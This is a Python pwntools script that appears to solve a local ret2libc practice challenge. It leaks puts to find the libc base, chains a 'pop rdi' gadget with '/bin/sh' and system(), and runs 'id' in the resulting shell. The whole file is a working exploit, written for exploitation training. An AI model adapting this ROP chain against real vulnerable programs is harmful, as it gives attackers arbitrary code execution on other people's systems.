from pwn import*
chal='/mnt/d/code/c/pwn-lab/chals/05-ret2libc/chal'
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
p_system=libc.symbols['system']
p_binsh=next(libc.search(b'/bin/sh'))
p_pop_rid=ROP(libc).find_gadget(['pop rdi','ret']).address
p=process(chal)
line=p.recvline()
leak=int(line.strip(),16)
base=leak-libc.symbols['puts']
print('leak=',hex(leak),"base=",hex(base))
payload=b'A'*40+p64(base+p_pop_rid)+p64(base+p_binsh)+p64(0x40101a)+p64(base+p_system)
print('payload长度=',len(payload))
import time
p.sendline(payload)
time.sleep(0.3)
p.sendline(b'id')
print(p.recvall(timeout=2).decode(errors="replace"))
